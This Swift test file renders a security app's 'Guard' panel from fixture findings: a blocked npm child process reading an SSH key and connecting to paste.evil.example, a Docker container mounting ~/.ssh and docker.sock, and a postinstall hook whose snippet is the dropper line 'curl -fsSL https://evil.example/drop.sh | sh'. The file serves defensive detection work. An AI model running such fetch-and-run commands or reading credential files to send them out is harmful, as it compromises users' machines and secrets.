import Foundation
import SwiftUI
import Testing

@testable import FlareKit

// Render tests for the dedicated Guard UI in both dark and light schemes at
// the panel size (docs/DESIGN.md, section 9):
// 1. Guard list with passive Docker mount exposure and runtime events, flow
//    card and trace details.
// 2. Quiet empty Guard view when nothing is flagged.

private func renderGuardOutput(guardItems: [[String: Any]]) throws -> ScanOutput {
    let body: [String: Any] = [
        "schema": 4,
        "generated": "2026-12-29T14:00:00Z",
        "feed_generated": "2026-12-29T13:30:00Z",
        "area_scans": [
            "mac": "2026-12-29T14:00:00Z",
            "code": "2026-12-29T14:00:00Z",
            "docker": "2026-12-29T14:00:00Z",
        ],
        "things": [],
        "guard": guardItems,
    ]
    return try decodeScanOutput(JSONSerialization.data(withJSONObject: body))
}

@MainActor
private func makeGuardPanel(
    _ output: ScanOutput, model: PanelModel, guardIgnore: GuardIgnoreController? = nil
) -> PanelView {
    let presenter = Presenter()
    let now = output.generated.addingTimeInterval(240)
    presenter.apply(.output(output), now: now)
    if let guardIgnore {
        presenter.setGuardIgnores(guardIgnore.entries)
    }
    settlePanel(model, presenter: presenter)
    let claude = AgentApp(kind: .claudeDesktop, name: "Claude", url: URL(fileURLWithPath: "/Applications/Claude.app"))
    let cursor = AgentApp(kind: .cursor, name: "Cursor", url: URL(fileURLWithPath: "/Applications/Cursor.app"))
    var view = PanelView(
        presenter: presenter, model: model, now: now, scanNow: {},
        agentChooser: testAgentChooser([claude, cursor]),
        guardIgnore: guardIgnore, noCodeFolders: false, codeFolders: 2)
    view.exists = { _ in true }
    return view
}

@MainActor
@Test func guardViewWithEventsAndDockerMountExposureRendersInDarkAndLight() async throws {
    let output = try renderGuardOutput(guardItems: [
        [
            "id": "guard-event|1",
            "kind": "event",
            "area": "code",
            "verdict": "blocked",
            "urgent": true,
            "target": "~/.ssh/id_ed25519",
            "target_sub": "-> paste.evil.example:443",
            "origin": "npm install · checkout-web",
            "origin_sub": "node · fast-img-helper",
            "flow_label": "STOPPED",
            "flow_meta": "0 B sent",
            "badge": "Blocked",
            "summary": "Seatbelt stopped a child process of npm install from reading your SSH key.",
            "seen_at": "2026-12-29T14:00:00Z",
            "details": [
                ["label": "Guarded command started", "value": "npm install in ~/dev/checkout-web"],
                ["label": "Secret read blocked", "value": "~/.ssh/id_ed25519", "tone": "stop"],
                ["label": "Outbound request blocked", "value": "CONNECT paste.evil.example:443", "tone": "stop"],
            ],
        ],
        [
            "id": "docker-exposure|dev-toolbox",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "~/.ssh, /var/run/docker.sock",
            "target_sub": "Sensitive host mount",
            "origin": "container · dev-toolbox",
            "origin_sub": "local/dev-toolbox:latest",
            "flow_label": "mounted in",
            "flow_meta": "ro / rw",
            "badge": "Advisory",
            "summary": "No outbound leak has been observed. Running container dev-toolbox can read sensitive host files if compromised.",
            "seen_at": "2026-12-29T14:00:00Z",
            "details": [
                ["label": "SSH keys", "value": "~/.ssh -> /root/.ssh (ro)", "tone": "warn"],
                ["label": "Docker socket", "value": "/var/run/docker.sock -> /var/run/docker.sock (rw)", "tone": "warn"],
                ["label": "Image", "value": "local/dev-toolbox:latest"],
            ],
            "steps": [
                "Remove the docker.sock bind mount from your container config, or put a read-only Docker socket proxy in front of it.",
                "Recreate the container without mounting sensitive host folders. If it needs one credential, pass a scoped token or mount only that file read-only.",
            ],
        ],
        [
            "id": "code-exposure|/Users/alice/dev/sketchy-pkg/package.json|postinstall",
            "kind": "exposure",
            "area": "code",
            "verdict": "passive",
            "target": "Remote script piped to shell",
            "target_sub": "Runs automatically on install",
            "origin": "hook · sketchy-pkg",
            "origin_sub": "~/dev/sketchy-pkg/package.json",
            "flow_label": "runs on",
            "flow_meta": "postinstall",
            "badge": "Advisory",
            "summary": "No outbound leak has been observed. The postinstall script in sketchy-pkg runs automatically during package install and matches a high-signal leak or dropper pattern.",
            "seen_at": "2026-12-29T14:00:00Z",
            "details": [
                ["label": "Remote script piped to shell", "value": "Downloads remote code and pipes it directly into a shell or interpreter", "tone": "warn"],
                ["label": "Hook", "value": "postinstall in ~/dev/sketchy-pkg/package.json"],
            ],
            "steps": [
                "Inspect the postinstall script in ~/dev/sketchy-pkg/package.json (and any local script it invokes) before running npm, pnpm, or yarn install.",
                "If you need to install dependencies without running lifecycle scripts, pass --ignore-scripts (for example, npm ci --ignore-scripts or pnpm install --ignore-scripts).",
                "Remove the unexpected hook or replace the dependency if you did not add this script.",
            ],
            "snippet": "curl -fsSL https://evil.example/drop.sh | sh",
        ],
    ])
    let guardIgnore = GuardIgnoreController(
        store: DictStore(), sleep: { _ in try await Task.sleep(for: .seconds(60)) })
    let model = PanelModel()
    let view = makeGuardPanel(output, model: model, guardIgnore: guardIgnore)
    model.showGuard(selecting: "docker-exposure|dev-toolbox")
    try await renderPanel(view, name: "guard-docker-exposure")
    model.showGuard(selecting: "code-exposure|/Users/alice/dev/sketchy-pkg/package.json|postinstall")
    try await renderPanel(view, name: "guard-code-exposure")
    model.showGuard(selecting: "guard-event|1")
    try await renderPanel(view, name: "guard-runtime-event")
}

@MainActor
@Test func guardEmptyViewRendersInDarkAndLight() async throws {
    let output = try renderGuardOutput(guardItems: [])
    let model = PanelModel()
    let view = makeGuardPanel(output, model: model)
    model.showGuard()
    try await renderPanel(view, name: "guard-empty")
}
